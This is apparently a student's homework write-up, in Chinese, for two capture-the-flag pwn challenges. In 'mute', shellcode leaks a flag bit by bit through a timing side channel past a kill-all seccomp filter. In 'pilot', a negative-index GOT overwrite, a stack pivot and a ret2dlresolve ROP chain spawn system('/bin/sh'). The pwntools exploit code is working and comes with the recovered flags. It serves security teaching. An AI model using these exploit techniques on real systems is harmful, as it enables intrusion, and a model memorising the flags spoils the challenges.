學號：415551013
姓名：呂安曦

# mute
## 題目

**mute**

「欸你沒開麥欸」
並附了 nc 連線和原始檔案 `chal.c`
## 分析
1. 程式啟動時把 Flag 讀入全域變數 `flag`
   ```c
   char flag[0x80];
	
	static void load_flag(void) {
	    int fd = open("/home/chal/flag.txt", O_RDONLY);
	    if (fd < 0) die("flag not found, contact admin");
	    if (read(fd, flag, sizeof(flag) - 1) <= 0)
	        die("flag read failed, contact admin");
	    close(fd);
	}
   ```
   `load_flag()` 在 `main()` 呼叫 `run_round()` 前執行 -> `fork()` 的子行程可以直接讀取 Flag
1. 主迴圈（1000 輪）簡化：
   ```c
   static void run_round(void) {
	    void *sc = mmap(NULL, 0x1000, PROT_READ | PROT_WRITE | PROT_EXEC,
	                    MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
	    ...
	    pid_t pid = fork();
	    ...
	    if (pid == 0) {
	        install_seccomp();
	        ((void (*)(void))sc)();
	        _exit(0);
	    }
	    ...
	    struct pollfd p = { .fd = pfd, .events = POLLIN };
	    if (poll(&p, 1, TIMEOUT_MS) == 0) kill(pid, SIGKILL);
	    ...
	}
   ```
   每輪
	- 開一塊「可讀可寫可執行」的記憶體
	- 使用者輸入 256 bytes 的 shellcode 進記憶體，`fork()` 出一個子行程去執行
	- 子行程在執行前先安裝 Seccomp
	  ```c
		static void install_seccomp(void) {
			struct sock_filter filter[] = {
				BPF_STMT(BPF_RET | BPF_K, SECCOMP_RET_KILL_PROCESS),
			};
			struct sock_fprog prog = {
				.len = sizeof(filter) / sizeof(filter[0]),
				.filter = filter,
			};
			if (prctl(PR_SET_NO_NEW_PRIVS, 1, 0, 0, 0)) _exit(1);
			if (syscall(SYS_seccomp, SECCOMP_SET_MODE_FILTER, 0, &prog)) 
				_exit(1);
		}
	  ```
	  所有 Syscall 都會導致子行程被終止
	- 父行程 200 毫秒後強制砍掉子行程 -> 可以從外部觀察每輪跑的時間是否滿 200ms 反推出 bit/byte 的值

## 解題
1. 【嘗試】確認 Seccomp
   ```bash
   python3 -c 'import sys; sys.stdout.buffer.write(b"\xc3" * 0x100)' > input.bin
   ```
   遇到 "Read-only file system" -> 改寫到 `/tmp` 再確認
   ```bash
   python3 -c 'import sys; sys.stdout.buffer.write(b"\xc3" * 0x100)' > /tmp/input.bin
   seccomp-tools dump -c "./chal < /tmp/input.bin"
   ```
   ![[HW3-1_seccomp.png]]
2. 檢查執行檔
   ![[HW3-1_checksec.png|439]]
   -> Flag 實際位址隨 ASLR 改變 -> 需要取得 PIE Base 和 offsets
3. 找 PIE base 和 offsets
	1. flag offset
	   ```bash
	   nm ./chal | grep ' flag$'
	   ```
	   結果：`0000000000004040 B flag` -> Flag 的 ELF 相對位移 = `0x4040`
	2. PIE Base
	   找到 `run_round()` 中執行 Shellcode 的地方
	   ```bash
	   objdump -d -M intel ./chal
	   ```
	   ![[HW3-1_Shellcode.png]]
	   CPU 執行 `call` 時，會把下一條指令的 Return Address 推入 Stack -> 取得 `PIE Base + 0x144d` 
	3. 將 rax 指向 flag
	   ```asm
	   mov rax, [rsp]
		sub rax, 0x144d
		add rax, 0x4040
	   ```

4. 逐 Bit 判斷
   ```python
   def test_bit(byte_index, bit_index, last_round=False):
	    mask = 1 << bit_index
	
	    sc = asm(f'''
	        mov rax, [rsp]
	        sub rax, {RET_OFFSET}
	        add rax, {FLAG_OFFSET}
	
	        mov bl, byte ptr [rax + {byte_index}]
	        test bl, {mask}
	        jnz slow
	    fast:
	        ud2
	    slow:
	        jmp slow
	    ''')
	
	    assert len(sc) <= SC_SIZE
	    sc = sc.ljust(SC_SIZE, b'\x90')
	
	    start = time.perf_counter()
	    r.send(sc)
	
	    if last_round:
	        r.recvuntil(b'bye\n')
	    else:
	        r.recvuntil(b'shellcode> ')
	
	    cost = time.perf_counter() - start
	    return int(cost > THRESHOLD)
   ```
   - `ud2`： x86-64 的非法指令，會觸發 `SIGILL`，使子行程立即終止 （快速結束）
   - `slow: \n jmp slow`：一直執行，直到父行程超過 `200 ms` 後終止（慢速結束）

-> 利用時間反推出 bit 的猜測值是否正確

5. 還原 flag
   ```python
   # 每個 byte 測 8 bits
	for byte_index in range(min(0x80, ROUNDS // 8)):
	    val = 0
	
	    for bit_index in range(8):
	        used_rounds += 1
	
	        bit = test_bit(
	            byte_index,
	            bit_index,
	            last_round=(used_rounds == ROUNDS)
	        )
	        val |= bit << bit_index
	
	    if val == 0:
	        break
	
	    flag.append(val)
	
	    print(f'flag[{byte_index:02d}] = 0x{val:02x} '
	          f'({chr(val) if 32 <= val <= 126 else "."})')
	
	    if val == ord('}'):
	        break
   ```


5. 結果
   ![[HW3-1_flag.png|536]]
   flag = `CTF{s1l3nc3_sp34k5_1n_m1ll1s3c0nd5}`






---
# pilot

## 題目

**pilot**

「自動駕駛已開啟」
並附了 nc 連線
## 分析
1. checksec：`checksec --file=./share/chal
   ![[HW3-2_checksec.png|304]]
   -->  No PIE：位址固定、Partial RELRO：GOT 可寫
   - 可以 GOT Hijack
   
2. 反組譯 `chal`得到 pseudocode，整理後
   ```c
	void gadgets() { ;}
	int main() {
		__int64 slot; // [rsp+8h] [rbp-8h]
		init();
		
		printf("callsign: "); read(0, callsign, 0x2000u);
		printf("slot: "); slot = read_long();
		if ( slot > 7 ) {
			puts("no such slot");
			exit(1);
		}
		if ( used != 0 ) {
			puts("slot already taken");
			exit(1);
		}
		used = 1;
		printf("value: "); slots[slot] = read_long();
		printf("cleared for takeoff, ");
		puts(callsign);
		return 0;
	}
   ```
   -> 使用者輸入 callsign、選擇一個 slot，並將數值存入該 slot，最後印出 callsign
   - `slot > 7` 只檢查上界，沒有檢查負數
   - 有 Buffer Overflow 的可能
   - `gadgets()` 沒有 pseudocode，但名字很可疑
   - 呼叫 `puts(callsign);`時 `rdi = &callsign` 
     -> 如果能找到指令讓 rsp 指向 callsign，就可以執行任意指令
     

## 解題
##### 解題流程
1. 【"callsign: "】`callsign`換成設計好的二段 ROP
	- 第一段：把 rsp 搬到 stack 中空出來、可寫入的記憶體，供 `ret2dlresolve` 操作
	- 第二段：執行 `ret2dlresolve`。讓動態連結器從 libc 查 `system` 的真實位址，再呼叫 `system("/bin/sh")`
2. 【"slot: "】：輸入 `idx` 讓 `slots[idx]` 對應到 `puts@got`
   --> `slots[idx]` = `puts()`
3. 【"value: "】`slots[idx]` 換成執行「`rsp = rdi; ret`」的指令
   --> `slots[idx]` = `puts()` = 執行「`rsp = rdi; ret`」
4. 執行 `puts(callsign)` 時 `rdi` = `&callsign`
   --> 呼叫「`rsp = rdi; ret`」= 「`rsp = &callsign; ret`」
5. return 從 stack 取地址（rsp 的位置） 
   --> 取 `&callsign` = 執行設計好的二段 ROP

##### 實作   
1. 進入 docker
2. 確認函數和指令位址
	![[HW3-2_gadget_func.png|408]]
	- pop rdi; ret：`0x40117a`
	- mov rsp,rdi; ret：`0x40117c`

	![[HW3-2_slot.png|407]]
	- callsign：`0x404060`
	- slot base： `0x406060`

	![[HW3-2_GOT.png|409]]
	- puts@GOT：`0x404000`
	
2. 設定本地 binary 檔
   ```python
   context.binary = elf = ELF("./chal", checksec=False)
   ```
3. 設計一段 ROP ：
   找離 `callsign`夠大的安全距離作為 `ret2dlresolve` 的位置
   ```python
	dist = 0xC00
	start = callsign + dist
	
	chain1 = flat(
	    pop_rdi,
	    start,
	    mov_rsp_rdi,
	)
   ```
4. 設計二段 ROP：
	1. 逐一測試 callsign 內可用的 resolver 資料位置，請 pwntools 建立 ret2dlresolve 資料
	   ```python
		rop = ROP(elf)
		candidates = []
		for d in range(dist + 0x80, 0x1f00, 8):
			dl_try = Ret2dlresolvePayload(
				elf,
				symbol="system",
				args=["/bin/sh"],
				data_addr=callsign + d,
			)
		
			if dl_try.unreliable:
				continue
			
			# 建立第二段 ROP
			rop_try = ROP(elf)
		    rop_try.raw(ret)              # 對齊堆疊位址
		    rop_try.ret2dlresolve(dl_try) # 交由 dynamic linker 解析
		    chain2_try = rop_try.chain()
			
			# 需要的最小 chain 長度
		    chain_size_try = max(
		        24,
		        dist + len(chain2_try),
		        d + len(dl_try.payload),
		    )
		
			# 確認資料和 chain 有足夠間隔且 chain <= read 上限 (0x2000)
		    if d >= dist + len(chain2_try) + 0x80 and chain_size_try <= 0x2000:
		        candidates.append(
		            (chain_size_try, d, dl_try, rop_try, chain2_try)
		        ) 
	   ```
	1. 選候選值
	   ```python
	   chain_size, data_off, dl, rop, chain2 = min(
		    candidates,
		    key=lambda item: item[0],
		)
		data_addr = callsign + data_off
	   ```
	2. 重新計算 chain 長度並填充 chain
	   ```python
		# 重新計算 chain 長度
		chain_size = max(
		    len(chain1),
		    dist + len(chain2),
		    data_off + len(dl.payload),
		)
		
		assert chain_size <= 0x2000, f"chain 超過 read 上限：{chain_size:#x}"
		assert data_off >= dist + len(chain2) + 0x80
		
		# 填充 chain
		chain = bytearray(chain_size)
		chain[:len(chain1)] = chain1              
		chain[dist:dist + len(chain2)] = chain2               
		chain[data_off:data_off + len(dl.payload)] = dl.payload   
	   ```
	   
	1. 送出 chain
	   ```python
	   r.sendafter(b"callsign: ", bytes(chain))
	   ```

2. 算出 `slots` 跟 `puts@GOT` 的距離作為 slots 的 index 輸入
   ```python
   r.recvuntil(b"slot: ")
	slot_idx = (puts_addr - slot_addr) // 8
	r.sendline(str(slot_idx).encode())
   ```
3. `slots[idx]` 換成執行「`rsp = rdi; ret`」的指令並進入互動模式
   ```python
   r.recvuntil(b"value: ")
	r.sendline(str(mov_rsp_rdi).encode())
	
	r.interactive()
   ```


4. 在 `/home/chal` 執行，取得 flag
   ![[HW3-2_flag.png|383]]
   flag = `CTF{y0u_h4v3_th3_c0ntr0l5_c4pt41n}`









